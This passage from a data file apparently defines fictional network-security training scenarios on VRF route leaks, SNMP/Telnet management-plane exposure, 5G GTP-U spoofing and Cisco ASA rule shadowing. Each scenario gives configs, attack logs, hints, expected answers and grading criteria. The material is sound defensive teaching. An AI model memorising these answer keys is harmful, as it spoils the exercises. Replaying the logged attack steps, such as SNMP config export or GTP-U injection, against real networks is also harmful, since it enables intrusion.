      'Remove "route-target import 65100:90" under vrf context PCI_CDE and "route-target import 65100:50" under vrf context GUEST_WIFI on DC-AGG-01 immediately.',
      'Reset any established TCP connections between 10.90.10.0/24 and 10.50.30.0/24 and audit SQL login attempts on 10.50.30.20.',
    ],
    remediationSteps: [
      'Enforce hub-and-spoke VRF routing so inter-VRF traffic transits FW-INTERNAL-01 (10.10.254.1) rather than direct route-target leaking between tenant VRFs.',
      'Attach explicit import route-maps (`import map`) to every VRF so only approved shared-services prefixes can ever be imported even if a route-target is mistyped.',
      'Add automated CI/CD pre-commit checks blocking PCI_CDE route-target imports in non-CDE VRF definitions.',
    ],
    recoverySteps: [
      'Refresh BGP VPNv4/unicast tables on DC-AGG-01 and verify legitimate shared-services DNS connectivity if required via FW-INTERNAL-01.',
    ],
    verificationSteps: [
      'Run "show ip route vrf GUEST_WIFI 10.50.30.20" on DC-AGG-01 to verify no route to 10.50.30.0/24 exists in GUEST_WIFI (or default route points strictly to FW-INTERNAL-01).',
      'Test TCP/1433 from 10.90.10.45 to 10.50.30.20 and verify FW-INTERNAL-01 logs and drops the packet under its GUEST_WIFI -> PCI_CDE deny rule.',
    ],
    keyTakeaways: [
      'Direct bidirectional VRF route-target imports on L3 switches bypass internal segmentation firewalls completely by short-circuiting forwarding in hardware.',
      'Always pair VRF route-targets with prefix-constraining import route-maps, especially around PCI-DSS and high-trust zones.',
    ],
    cybersecurityConcepts: ['VRF Route-Target Leaking', 'Firewall Bypass via L3 Switching', 'PCI-DSS Network Segmentation'],
  },
  {
    code: 'NDH',
    domain: 'Network Device Hardening',
    environment: 'Core Infrastructure Management Plane (Cisco IOS-XE)',
    titles: {
      Easy: 'Exposed SNMPv2c Read-Write Community Permitting Unauthorized Config TFTP Pull',
      Medium: 'Unrestricted Management-Plane SNMP RW and Legacy Telnet Exposure on Core Router',
      Hard: 'Control-Plane Management Exposure Chaining SNMPv2c RW Config Write with Telnet VTY Access',
      Expert: 'Multi-Protocol Management-Plane Hardening Failure Across SNMP RW, HTTP Server, and VTY Lines',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Configuration drift alerts fired on core router CORE-RTR-03 (10.10.0.3) after an unauthorized external host (198.51.100.88) triggered an SNMP-initiated configuration copy to a remote TFTP listener and opened an unencrypted management session.',
    objective:
      'Identify the management-plane hardening weaknesses on CORE-RTR-03 that enabled 198.51.100.88 to extract and modify state, and specify complete hardening steps.',
    coreArtifacts: [
      {
        label: 'CORE-RTR-03 Management-Plane Running Config',
        category: 'Cisco IOS-XE Config',
        formatHint: 'config',
        content: [
          'ip http server',
          'snmp-server community netops-rw RW',
          'snmp-server community public RO',
          '!',
          'line vty 0 4',
          ' login local',
          ' transport input telnet ssh',
          '!',
          'interface GigabitEthernet0/0/0',
          ' description WAN-Uplink',
          ' ip address 203.0.113.10 255.255.255.252',
        ].join('\n'),
      },
      {
        label: 'CORE-RTR-03 Syslog Management Events',
        category: 'Syslog',
        formatHint: 'syslog',
        content: [
          '2026-11-21T03:14:08Z CORE-RTR-03 %SNMP-3-AUTH_WRITE: SNMP Write request for ccCopyEntry from 198.51.100.88 via UDP/161 (community: netops-rw)',
          '2026-11-21T03:14:10Z CORE-RTR-03 %SYS-5-CONFIG_P: Running-config copied via TFTP to 198.51.100.88',
          '2026-11-21T03:15:02Z CORE-RTR-03 %SEC_LOGIN-5-LOGIN_SUCCESS: Login Success [user: backup_ops] [Source: 198.51.100.88] [localport: 23]',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'CORE-RTR-03 Local User Credential Snippet',
        category: 'Cisco IOS-XE Config',
        formatHint: 'config',
        content: [
          'service password-encryption',
          'username netadmin algorithm-type scrypt secret 9 $9$k8V2mQ9x$7Lp0wR3sT1yU4iO6pA8sD0fG2hJ4kL6zX8cV0bN2mQ',
          'username backup_ops password 7 0822455D0A160618',
        ].join('\n'),
      },
      {
        label: 'WAN Edge Control-Plane Policing Stats',
        category: 'Router Telemetry',
        formatHint: 'syslog',
        content: [
          'CORE-RTR-03# show policy-map control-plane',
          '  Class-map: class-default (match-any)',
          '    24810 packets, 2194880 bytes; action: transmit (No CoPP mgmt drop policy attached)',
          '  Active UDP/161 listeners reachable on 203.0.113.10 and 10.10.0.3',
        ].join('\n'),
      },
      {
        label: 'NMS Polling Schedule Log (10.10.50.20)',
        category: 'NMS Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-11-21T03:10:00Z nms-poller-01: polled CORE-RTR-03 (10.10.0.3) via UDP/161 ifHCInOctets status=OK',
          '2026-11-21T03:15:00Z nms-poller-01: polled CORE-RTR-03 (10.10.0.3) via UDP/161 ifHCInOctets status=OK',
          '2026-11-21T03:15:05Z nms-poller-01: note — NMS uses read-only polling from 10.10.50.20 only; SNMP write is never used.',
        ].join('\n'),
      },
      {
        label: 'CORE-RTR-03 Post-Login Command Accounting',
        category: 'AAA Accounting Log',
        formatHint: 'syslog',
        content: [
          '2026-11-21T03:15:09Z CORE-RTR-03 %PARSER-5-CFGLOG_LOGGEDCMD: User:backup_ops logged command:show ip route',
          '2026-11-21T03:15:18Z CORE-RTR-03 %PARSER-5-CFGLOG_LOGGEDCMD: User:backup_ops logged command:ip route 198.51.100.88 255.255.255.255 GigabitEthernet0/0/0 203.0.113.9',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'CORE-RTR-03 connected to external WAN 203.0.113.10/30 and internal management NMS 10.10.50.20.',
      nodes: [
        { id: 'rtr3', label: 'CORE-RTR-03', type: 'router', ipOrCidr: '10.10.0.3', zone: 'Core Routing', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'wan', label: 'External Peer 198.51.100.88', type: 'cloud', ipOrCidr: '198.51.100.88', zone: 'Untrusted WAN', evidenceIds: ['ev-2'] },
        { id: 'nms', label: 'NMS-POLLER-01', type: 'server', ipOrCidr: '10.10.50.20', zone: 'Mgmt Zone', evidenceIds: ['ev-1'] },
      ],
      links: [
        { from: 'wan', to: 'rtr3', label: 'Gi0/0/0 203.0.113.10', protocol: 'UDP/161, TCP/23' },
        { from: 'nms', to: 'rtr3', label: 'Internal Mgmt', protocol: 'UDP/161, TCP/22' },
      ],
    },
    hints: [
      'Trace how 198.51.100.88 was able to pull the running configuration before logging in on port 23.',
      'Inspect the SNMP community permissions, VTY transport protocols, HTTP server setting, and missing management ACLs on CORE-RTR-03.',
      'Disable SNMPv1/v2c RW/RO communities in favor of SNMPv3 authPriv restricted to 10.10.50.20, disable Telnet and ip http server, rotate credentials with scrypt secrets, and apply VTY/iACL/CoPP filters.',
    ],
    expectedAnswer:
      'CORE-RTR-03 exposed unauthenticated-by-IP SNMPv2c read-write ("snmp-server community netops-rw RW") and read-only communities without an SNMP ACL, permitted cleartext Telnet ("transport input telnet ssh") without a VTY access-class ACL, left "ip http server" enabled, and stored local user backup_ops with reversible Cisco Type-7 obfuscation. External host 198.51.100.88 abused SNMPv2c RW (ccCopyEntry over UDP/161) to exfiltrate the running config via TFTP, decoded the weak credential, and logged in via Telnet (TCP/23). Remove SNMPv1/v2c communities and migrate to SNMPv3 authPriv restricted by ACL to NMS 10.10.50.20, restrict VTY lines to "transport input ssh" with an inbound access-class ACL, disable "no ip http server", rotate all local secrets to algorithm-type scrypt (Type-9) and AAA, and audit/roll back unauthorized config changes.',
    evaluationCriteria: [
      'Identify the SNMPv2c RW community ("netops-rw" without ACL) that allowed 198.51.100.88 to copy running-config via TFTP over UDP/161.',
      'Identify cleartext Telnet on VTY lines without an access-class ACL (plus ip http server / reversible Type-7 credential exposure) enabling port 23 login.',
      'Specify comprehensive hardening: SNMPv3 authPriv with NMS ACL, SSHv2-only VTY with management ACL, disabling ip http server, rotating secrets to scrypt, and rolling back unauthorized routes.',
    ],
    incidentSummary:
      'External host 198.51.100.88 exploited an unrestricted SNMPv2c read-write community ("netops-rw") on CORE-RTR-03 to export the running configuration via TFTP and subsequently logged into VTY over cleartext Telnet (TCP/23) as backup_ops.',
    rootCause:
      'CORE-RTR-03 lacked management-plane isolation and protocol hardening: it configured an ACL-free SNMPv2c RW community reachable from the WAN interface (203.0.113.10), allowed Telnet on line vty 0 4 with no inbound access-class ACL, left the cleartext HTTP server active, and stored backup_ops using reversible Type-7 password encoding.',
    primaryFinding1:
      'Configures "snmp-server community netops-rw RW", "ip http server", and "transport input telnet ssh" on VTY lines with zero management ACLs.',
    primaryConclusion1:
      'Exposes unencrypted and write-capable management services directly to untrusted WAN networks.',
    primaryFinding2:
      'Logs an SNMP ccCopyEntry write from 198.51.100.88 exporting running-config via TFTP at 03:14:08Z followed by a TCP/23 Telnet login for backup_ops at 03:15:02Z.',
    primaryConclusion2:
      'Proves the two-stage attack chain from SNMP config exfiltration to unauthorized interactive VTY access.',
    extraFinding3:
      'Reveals `backup_ops` stored as reversible Cisco Type-7 password ciphertext (`password 7 0822455D0A160618`) alongside `netadmin` using modern `scrypt` (`secret 9`).',
    extraConclusion3:
      'Explains how the TFTP-exfiltrated running configuration yielded instantly recoverable plaintext credentials for the subsequent Telnet login.',
    containmentSteps: [
      'Terminate active VTY sessions from 198.51.100.88, immediately remove the SNMPv2c RW/RO community lines, and apply an emergency VTY access-class ACL blocking external sources.',
      'Inspect and roll back unauthorized configuration changes (including static route modifications) against the golden config.',
    ],
    remediationSteps: [
      'Migrate monitoring to SNMPv3 `priv` (authPriv SHA/AES-128+) bound to an SNMP ACL permitting only NMS 10.10.50.20.',
      'Configure `transport input ssh` and `ip ssh version 2` on all VTY lines with a strict management-plane `access-class` ACL, and run `no ip http server` and `no ip http secure-server` if unused.',
      'Remove reversible Type-7 passwords, rotate all local break-glass accounts to `algorithm-type scrypt` secrets, and enforce CoPP / infrastructure ACLs on WAN interfaces.',
    ],
    recoverySteps: [
      'Re-onboard CORE-RTR-03 into NMS-POLLER-01 (10.10.50.20) using SNMPv3 authPriv credentials and verify clean configuration diff against golden baseline.',
    ],
    verificationSteps: [
      'Confirm `show snmp community` lists no v1/v2c communities and external UDP/161 and TCP/23 probes to 203.0.113.10 are dropped.',
      'Verify SSHv2 login succeeds only from authorized management subnet 10.10.50.0/24 and SNMPv3 polling from 10.10.50.20 succeeds.',
    ],
    keyTakeaways: [
      'SNMPv1/v2c read-write communities allow full remote configuration extraction and modification via ccCopyEntry MIBs without interactive shell access.',
      'Cisco Type-7 password encryption is trivially reversible; management planes require SNMPv3 authPriv, SSHv2, scrypt secrets, and strict management ACLs.',
    ],
    cybersecurityConcepts: ['SNMPv2c RW Exploitation', 'Management-Plane Hardening', 'Cryptographic Credential Storage'],
  },
  {
    code: 'TEL',
    domain: 'Telecom and Broadband Network Security',
    environment: '5G/LTE Mobile Packet Core & Gi-LAN / N6 Edge',
    titles: {
      Easy: 'Exposed GTP-U Port on External N6 Interface Permitting Spoofed Subscriber Encapsulation',
      Medium: 'Unfiltered Roaming GTP-C/GTP-U Edge Allowing Unauthorized Tunnel Injection into UPF',
      Hard: 'Mobile Packet Core UPF N6/SGi ACL Gap Enabling External GTP-U Inner-Packet Spoofing',
      Expert: '5G UPF and Roaming SEPP/IPX Perimeter Misconfiguration Exposing Internal RAN/Core Subnets',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Carrier SOC telemetry flagged unexpected UDP/2152 (GTP-U) packets entering 5G User Plane Function UPF-EDGE-01 (203.0.113.50) from public internet host 198.51.100.140 on the N6 internet interface, encapsulating inner IP packets addressed to internal OAM server 10.120.10.15.',
    objective:
      'Determine why UPF-EDGE-01 accepted and decapsulated external GTP-U traffic from 198.51.100.140 toward 10.120.10.15 and define the telecom perimeter controls required.',
    coreArtifacts: [
      {
        label: 'N6-BORDER-FW Policy and UPF Interface Config',
        category: 'Telecom Firewall Config',
        formatHint: 'firewall',
        content: [
          'set security zones security-zone N6-INTERNET interfaces xe-0/0/0.0',
          'set security zones security-zone PACKET-CORE interfaces xe-0/0/1.0',
          'set security policies from-zone N6-INTERNET to-zone PACKET-CORE policy N6-INBOUND match source-address any',
          'set security policies from-zone N6-INTERNET to-zone PACKET-CORE policy N6-INBOUND match destination-address UPF-N6-POOL-203.0.113.50',
          'set security policies from-zone N6-INTERNET to-zone PACKET-CORE policy N6-INBOUND match application junos-udp-any',
          'set security policies from-zone N6-INTERNET to-zone PACKET-CORE policy N6-INBOUND then permit',
          '# Expected GTP-U peers exist only on N3 RAN (10.110.0.0/16) and N9 IPX roaming (172.28.10.0/24), never on N6-INTERNET.',
        ].join('\n'),
      },
      {
        label: 'UPF-EDGE-01 GTP-U Decapsulation and Security Log',
        category: 'Packet Core Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-11-22T06:31:12Z UPF-EDGE-01 upf-datapath[4012]: rx_iface=N6 outer_src=198.51.100.140:2152 outer_dst=203.0.113.50:2152 teid=0x000104a2 gtpu_listener=ALL_VRFS',
          '2026-11-22T06:31:12Z UPF-EDGE-01 upf-datapath[4012]: decapsulated inner_src=100.64.12.88 inner_dst=10.120.10.15 proto=TCP dport=443 vrf_leak=OAM_REACHABLE',
          '2026-11-22T06:31:13Z OAM-SRV-01 nginx[1990]: client=100.64.12.88 "GET /api/v1/gnb-inventory HTTP/1.1" status=401',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'UPF-EDGE-01 VRF and Listener Binding Config',
        category: 'Packet Core Config',
        formatHint: 'config',
        content: [
          'upf-service gtpu-bind {',
          '  listen-address 0.0.0.0 port 2152;',
          '  n3-peer-subnet 10.110.0.0/16;',
          '  n9-roaming-subnet 172.28.10.0/24;',
          '  n6-egress-vrf INTERNET_UE_NAT;',
          '  inner-egress-acl NONE;',
          '}',
        ].join('\n'),
      },
      {
        label: 'N3 RAN gNodeB Tunnel Table Sample',
        category: 'RAN Core Telemetry',
        formatHint: 'syslog',
        content: [
          'TEID        Peer_gNB_IP     UE_IPv4         Session_State   Interface',
          '0x000104a2  10.110.14.22    100.64.12.88    ACTIVE          N3-RAN',
          '0x000104a3  10.110.14.23    100.64.12.89    ACTIVE          N3-RAN',
        ].join('\n'),
      },
      {
        label: 'IPX Roaming Partner Maintenance Notice',
        category: 'Partner Operations Log',
        formatHint: 'syslog',
        content: [
          '2026-11-22T02:00:00Z IPX-MAINT-901: Roaming partner N9/S8 peers remain strictly within 172.28.10.0/24 over dedicated IPX interconnect.',
          '2026-11-22T02:10:00Z IPX-MAINT-901: Zero roaming traffic traverses the public N6 internet border (xe-0/0/0.0).',
        ].join('\n'),
      },
      {
        label: 'OAM-SRV-01 Firewall Audit Log (10.120.10.15)',
        category: 'Host Firewall Log',
        formatHint: 'syslog',
        content: [
          '2026-11-22T06:31:13Z OAM-SRV-01 kernel: IN=eth0 SRC=100.64.12.88 DST=10.120.10.15 PROTO=TCP SPT=48910 DPT=443 SYN',
          '2026-11-22T06:31:15Z OAM-SRV-01 kernel: IN=eth0 SRC=100.64.12.88 DST=10.120.10.15 PROTO=TCP SPT=48912 DPT=22 DROP',
        ].join('\n'),
      },
    ],
    topology: {
      summary: '5G UPF-EDGE-01 bridging N3 RAN (10.110.0.0/16), OAM (10.120.10.0/24), and N6 Internet via N6-BORDER-FW.',
      nodes: [
        { id: 'inet', label: 'External Host 198.51.100.140', type: 'cloud', ipOrCidr: '198.51.100.140', zone: 'N6 Internet', evidenceIds: ['ev-2'] },
        { id: 'n6fw', label: 'N6-BORDER-FW', type: 'firewall', ipOrCidr: '203.0.113.49', zone: 'N6 Edge', evidenceIds: ['ev-1'] },
        { id: 'upf1', label: 'UPF-EDGE-01', type: 'router', ipOrCidr: '203.0.113.50', zone: 'Packet Core', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'oam1', label: 'OAM-SRV-01', type: 'server', ipOrCidr: '10.120.10.15', zone: 'Core OAM', evidenceIds: ['ev-2'] },
      ],
      links: [
        { from: 'inet', to: 'n6fw', label: 'Public WAN', protocol: 'UDP/2152' },
        { from: 'n6fw', to: 'upf1', label: 'N6 Interface', protocol: 'IPv4' },
        { from: 'upf1', to: 'oam1', label: 'Internal Core Route', protocol: 'TCP/443' },
      ],
    },
    hints: [
      'Ask why GTP-U (UDP/2152) tunneling packets would ever legitimately arrive from the public internet on an N6 interface.',
      'Inspect N6-BORDER-FW policy N6-INBOUND and UPF-EDGE-01 GTP-U listener bindings and inner-packet routing toward 10.120.10.15.',
      'Block inbound GTP-C/GTP-U (UDP/2123, UDP/2152) on N6-BORDER-FW, bind GTP-U strictly to N3/N9 interfaces with peer source validation, and isolate UE traffic from OAM 10.120.10.0/24.',
    ],
    expectedAnswer:
      'N6-BORDER-FW permitted arbitrary inbound UDP (`junos-udp-any`, including GTP-U UDP/2152) from the public internet to UPF-EDGE-01 (203.0.113.50), while UPF-EDGE-01 bound its GTP-U listener across all interfaces/VRFs (`0.0.0.0:2152`) without outer-peer source verification or inner-packet ACLs preventing subscriber payloads (`100.64.12.88`) from routing to internal OAM server 10.120.10.15. External host 198.51.100.140 injected spoofed GTP-U packets matching active TEID 0x000104a2 to reach 10.120.10.15. Explicitly block GTP-U (UDP/2152) and GTP-C (UDP/2123) on N6-BORDER-FW (permitting only legitimate return NAT state), bind UPF GTP-U strictly to N3 (10.110.0.0/16) and N9 (172.28.10.0/24) interfaces with outer source-IP validation against active gNB/roaming peers, and enforce strict VRF/ACL isolation blocking subscriber CGNAT (`100.64.0.0/10`) from reaching OAM (`10.120.10.0/24`).',
    evaluationCriteria: [
      'Identify that N6-BORDER-FW allowed inbound UDP/2152 (`junos-udp-any`) from untrusted N6 internet host 198.51.100.140 to UPF-EDGE-01 (203.0.113.50).',
      'Identify that UPF-EDGE-01 accepted GTP-U on its N6 interface without outer-peer IP validation and routed decapsulated inner packets (`100.64.12.88`) into internal OAM (`10.120.10.15`).',
      'Specify telecom-grade remediation blocking GTP on N6, binding GTP-U exclusively to N3/N9 interfaces with peer IP verification, and isolating UE subnets from OAM.',
    ],
    incidentSummary:
      'External host 198.51.100.140 sent crafted GTP-U (UDP/2152) packets through N6-BORDER-FW to UPF-EDGE-01 (203.0.113.50), abusing an unrestricted GTP-U listener and missing UE-to-OAM isolation to probe internal management server 10.120.10.15.',
    rootCause:
      'N6-BORDER-FW configured a permissive inbound `junos-udp-any` rule toward 203.0.113.50, and UPF-EDGE-01 listened for UDP/2152 across all interfaces (`ALL_VRFS` / `0.0.0.0`) without verifying that outer GTP-U source IPs matched registered N3 gNodeBs (10.110.0.0/16) or N9 IPX peers (172.28.10.0/24), nor blocking decapsulated UE payloads from routing to OAM subnet 10.120.10.0/24.',
    primaryFinding1:
      'Permits `junos-udp-any` from `N6-INTERNET` (`any`) to `203.0.113.50` on N6-BORDER-FW.',
    primaryConclusion1:
      'Allows mobile core tunneling protocols (UDP/2152 GTP-U) to enter from the public internet where GTP never belongs.',
    primaryFinding2:
      'Shows UPF-EDGE-01 receiving UDP/2152 on N6 from 198.51.100.140 with TEID 0x000104a2 and forwarding decapsulated inner TCP/443 traffic to OAM server 10.120.10.15.',
    primaryConclusion2:
      'Proves external GTP-U encapsulation injection reached internal telecom management infrastructure.',
    extraFinding3:
      'Shows GTP-U bound to 0.0.0.0:2152 with `inner-egress-acl NONE` while active TEID 0x000104a2 legitimately belonged to N3 gNodeB 10.110.14.22.',
    extraConclusion3:
      'Demonstrates missing outer-source TEID binding validation and missing UE-to-OAM data-plane isolation.',
    containmentSteps: [
      'Immediately block inbound UDP/2152 and UDP/2123 (and replace `junos-udp-any` with stateful NAT egress return-only rules) on N6-BORDER-FW.',
      'Apply an immediate ACL isolating OAM subnet 10.120.10.0/24 from subscriber pool 100.64.0.0/10 and audit OAM-SRV-01 access logs.',
    ],
    remediationSteps: [
      'Bind UPF-EDGE-01 GTP-U sockets strictly to dedicated N3 and N9 interfaces/VRFs and disable GTP listening on N6.',
      'Enable strict outer-header source validation on UPF-EDGE-01 so TEID packets are accepted only from the authenticated gNodeB (10.110.0.0/16) or roaming UPF (172.28.10.0/24) associated with the PFCP session.',
      'Enforce inner-packet egress ACLs and VRF separation so decapsulated UE traffic can reach only internet N6 egress, never RAN, core signaling, or OAM subnets.',
    ],
    recoverySteps: [
      'Verify normal subscriber N6 internet NAT sessions and N3/N9 GTP-U tunnels remain uninterrupted after tightening N6 border rules.',
    ],
    verificationSteps: [
      'Send external UDP/2152 test probes toward 203.0.113.50 from outside N6-BORDER-FW and verify 100% packet drop at the perimeter firewall.',
      'Confirm UPF-EDGE-01 `gtpu-bind` listens solely on N3/N9 addresses and inner UE test packets toward 10.120.10.15 are denied.',
    ],
    keyTakeaways: [
      'GTP-C and GTP-U belong exclusively on N3/N9/S1-U/S5/S8 interfaces; an N6/SGi internet interface must never accept inbound GTP tunnels.',
      'UPFs must validate outer GTP source IPs against PFCP session state and strictly isolate decapsulated subscriber planes from OAM networks.',
    ],
    cybersecurityConcepts: ['5G N6 Perimeter Filtering', 'GTP-U Encapsulation Spoofing', 'Mobile Core Plane Isolation'],
  },
  {
    code: 'FWL',
    domain: 'Firewall and ACL Security',
    environment: 'Enterprise DMZ & Data Center Perimeter (Cisco ASA)',
    titles: {
      Easy: 'Overbroad DMZ Firewall Rule Exposing Internal Database Port',
      Medium: 'Shadowed Cisco ASA Outside ACL Permitting Unauthenticated Redis Access in DMZ',
      Hard: 'Object-Group Drift and Rule-Order Shadowing Exposing Internal API Admin Listener',
      Expert: 'Bidirectional NAT and Object-Group Expansion Bypassing ASA Explicit Deny Policy',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Threat monitoring detected external IP 198.51.100.63 connecting directly to TCP/6379 (Redis) on DMZ cache node DMZ-CACHE-02 (172.16.40.25) behind perimeter firewall ASA-EDGE-01 (203.0.113.2), even though line 3 of the outside ACL explicitly denies TCP/6379.',
    objective:
      'Analyze the Cisco ASA policy and logs to explain why TCP/6379 connections to 172.16.40.25 were permitted and provide accurate Cisco ASA remediation commands.',
    coreArtifacts: [
      {
        label: 'ASA-EDGE-01 Object-Groups and Outside ACL',
        category: 'Cisco ASA Config',
        formatHint: 'firewall',
        content: [
          'nameif GigabitEthernet0/0 outside security-level 0',
          'nameif GigabitEthernet0/1 dmz security-level 50',
          'object-group network OG-DMZ-PUBLIC-WEB',
          ' network-object 172.16.40.0 255.255.255.0',
          'object-group service OG-WEB-PORTS tcp',
          ' port-object eq 443',
          ' port-object range 6000 7000',
          '!',
          'access-list OUTSIDE-IN line 1 extended permit tcp any object-group OG-DMZ-PUBLIC-WEB object-group OG-WEB-PORTS',
          'access-list OUTSIDE-IN line 2 extended deny tcp any host 172.16.40.25 eq 6379 log',
          'access-list OUTSIDE-IN line 3 extended deny ip any any log',
          'access-group OUTSIDE-IN in interface outside',
        ].join('\n'),
      },
      {
        label: 'ASA-EDGE-01 Syslog and ACL Hit Counters',
        category: 'Cisco ASA Syslog',
        formatHint: 'syslog',
        content: [
          '2026-11-23T15:08:44Z ASA-EDGE-01 %ASA-6-302013: Built inbound TCP connection 994120 for outside:198.51.100.63/53910 (198.51.100.63/53910) to dmz:172.16.40.25/6379 (203.0.113.25/6379)',
          'ASA-EDGE-01# show access-list OUTSIDE-IN',
          'access-list OUTSIDE-IN line 1 extended permit tcp any object-group OG-DMZ-PUBLIC-WEB object-group OG-WEB-PORTS (hitcnt=14820)',
          '  access-list OUTSIDE-IN line 1 extended permit tcp any 172.16.40.0 255.255.255.0 range 6000 7000 (hitcnt=312)',
          'access-list OUTSIDE-IN line 2 extended deny tcp any host 172.16.40.25 eq 6379 log (hitcnt=0)',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'ASA-EDGE-01 NAT Table Excerpt',
        category: 'Cisco ASA Config',
        formatHint: 'config',
        content: [
          'object network OBJ-DMZ-WEB-01',
          ' host 172.16.40.10',
          ' nat (dmz,outside) static 203.0.113.10',
          'object network OBJ-DMZ-CACHE-02',
          ' host 172.16.40.25',
          ' nat (dmz,outside) static 203.0.113.25',
        ].join('\n'),
      },
      {
        label: 'DMZ-CACHE-02 Redis Daemon Log (172.16.40.25)',
        category: 'Application Log',
        formatHint: 'syslog',
        content: [
          '2026-11-23T15:08:44Z redis-server[1420]: Accepted 198.51.100.63:53910',
          '2026-11-23T15:08:44Z redis-server[1420]: Client 198.51.100.63 rejected command CONFIG GET dir — NOAUTH Authentication required.',
          '2026-11-23T15:08:46Z redis-server[1420]: Client 198.51.100.63 closed connection after 4 unauthenticated AUTH probes.',
        ].join('\n'),
      },
      {
        label: 'Firewall Change Ticket History',
        category: 'Change Management Log',
        formatHint: 'syslog',
        content: [
          '2026-11-22T19:00:00Z CHG-6019: Added temporary range 6000-7000 to OG-WEB-PORTS and 172.16.40.0/24 to OG-DMZ-PUBLIC-WEB for staging websocket demo on 172.16.40.12:6443.',
          '2026-11-23T09:00:00Z CHG-6024: Appended line 2 deny rule for 172.16.40.25:6379 without checking object-group expansion in line 1.',
        ].join('\n'),
      },
      {
        label: 'DMZ-WEB-01 Reverse Proxy Health Check',
        category: 'Web Server Log',
        formatHint: 'syslog',
        content: [
          '2026-11-23T15:09:00Z DMZ-WEB-01 nginx[880]: upstream redis=172.16.40.25:6379 local_dmz_status=HEALTHY',
          '2026-11-23T15:09:00Z DMZ-WEB-01 nginx[880]: public listener 172.16.40.10:443 active; DMZ-CACHE-02 requires zero external NAT or outside ingress.',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'ASA-EDGE-01 protecting DMZ web server 172.16.40.10 and internal cache node 172.16.40.25.',
      nodes: [
        { id: 'ext', label: 'Internet Host 198.51.100.63', type: 'cloud', ipOrCidr: '198.51.100.63', zone: 'outside', evidenceIds: ['ev-2'] },
        { id: 'asa1', label: 'ASA-EDGE-01', type: 'firewall', ipOrCidr: '203.0.113.2', zone: 'Perimeter', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'web1', label: 'DMZ-WEB-01', type: 'server', ipOrCidr: '172.16.40.10', zone: 'dmz', evidenceIds: ['ev-1'] },
        { id: 'cache2', label: 'DMZ-CACHE-02', type: 'server', ipOrCidr: '172.16.40.25', zone: 'dmz', evidenceIds: ['ev-1', 'ev-2'] },
      ],
      links: [
        { from: 'ext', to: 'asa1', label: 'WAN Gi0/0', protocol: 'TCP/443,6379' },
        { from: 'asa1', to: 'web1', label: 'DMZ Gi0/1', protocol: 'TCP/443' },
        { from: 'asa1', to: 'cache2', label: 'DMZ Gi0/1', protocol: 'TCP/6379' },
      ],
    },
    hints: [
      'Check the hit counters on OUTSIDE-IN lines 1 and 2 to see which ACE matched packets to 172.16.40.25:6379.',
      'Expand both object-groups referenced in OUTSIDE-IN line 1 (`OG-DMZ-PUBLIC-WEB` and `OG-WEB-PORTS`) and notice how Cisco ASA subnet masks define the DMZ scope.',
      'Scope OG-DMZ-PUBLIC-WEB strictly to authorized public web hosts (such as 172.16.40.10), replace port range 6000-7000 with explicit ports, remove static outside NAT on 172.16.40.25, and place explicit denies before broad permits.',
    ],
    expectedAnswer:
      'OUTSIDE-IN line 1 shadows line 2 because `OG-DMZ-PUBLIC-WEB` covers the entire `172.16.40.0 255.255.255.0` subnet (including 172.16.40.25) and `OG-WEB-PORTS` permits TCP `range 6000 7000` (which includes Redis TCP/6379), combined with an unnecessary static outside NAT (`203.0.113.25`) on DMZ-CACHE-02. Under top-down first-match ACL processing, line 1 permits 198.51.100.63 -> 172.16.40.25:6379 before line 2 (`hitcnt=0`) is ever evaluated. Restrict `OG-DMZ-PUBLIC-WEB` to explicit public web hosts (`network-object host 172.16.40.10`), remove `port-object range 6000 7000` from `OG-WEB-PORTS` in favor of explicit authorized ports, remove the static outside NAT on 172.16.40.25 if external reachability is unneeded, clear active connections (`clear conn address 172.16.40.25`), and verify TCP/6379 is denied.',
    evaluationCriteria: [
      'Identify that OUTSIDE-IN line 1 shadows line 2 (`hitcnt=0`) because `OG-DMZ-PUBLIC-WEB` (`172.16.40.0 255.255.255.0`) and `OG-WEB-PORTS` (`range 6000 7000`) encompass `172.16.40.25:6379`.',
      'Use valid Cisco ASA object-group/ACL syntax (ASA subnet masks or `host`, never IOS wildcard masks) to tighten host and port scopes and remove unnecessary public static NAT on 172.16.40.25.',
      'Include active connection clearing and post-change ACL hit-counter verification preserving TCP/443 to 172.16.40.10.',
    ],
    incidentSummary:
      'External host 198.51.100.63 reached Redis (TCP/6379) on DMZ-CACHE-02 (172.16.40.25) because object-group expansion in OUTSIDE-IN line 1 permitted TCP 6000-7000 across all of 172.16.40.0/24, shadowing the explicit TCP/6379 deny rule on line 2.',
    rootCause:
      'On ASA-EDGE-01, `OG-DMZ-PUBLIC-WEB` included the entire `172.16.40.0 255.255.255.0` DMZ subnet instead of specific web servers, `OG-WEB-PORTS` included `port-object range 6000 7000`, and 172.16.40.25 had a static outside NAT (`203.0.113.25`). Because ASA evaluates ACLs top-down, line 1 matched TCP/6379 traffic first, rendering line 2 unreachable (`hitcnt=0`).',
    primaryFinding1:
      'Defines `OG-DMZ-PUBLIC-WEB` as `172.16.40.0 255.255.255.0` and `OG-WEB-PORTS` with `port-object range 6000 7000` in line 1 ahead of the line 2 deny rule.',
    primaryConclusion1:
      'Proves line 1 matches `172.16.40.25` on port `6379` before line 2 can execute.',
    primaryFinding2:
      'Logs inbound connection 994120 from `198.51.100.63` to `172.16.40.25/6379` while `show access-list` reports 312 hits on the expanded range ACE and `hitcnt=0` on line 2.',
    primaryConclusion2:
      'Confirms active ACL shadowing in production traffic.',
    extraFinding3:
      'Shows `172.16.40.25` mapped to public static NAT `203.0.113.25` even though only internal DMZ web server `172.16.40.10` consumes Redis.',
    extraConclusion3:
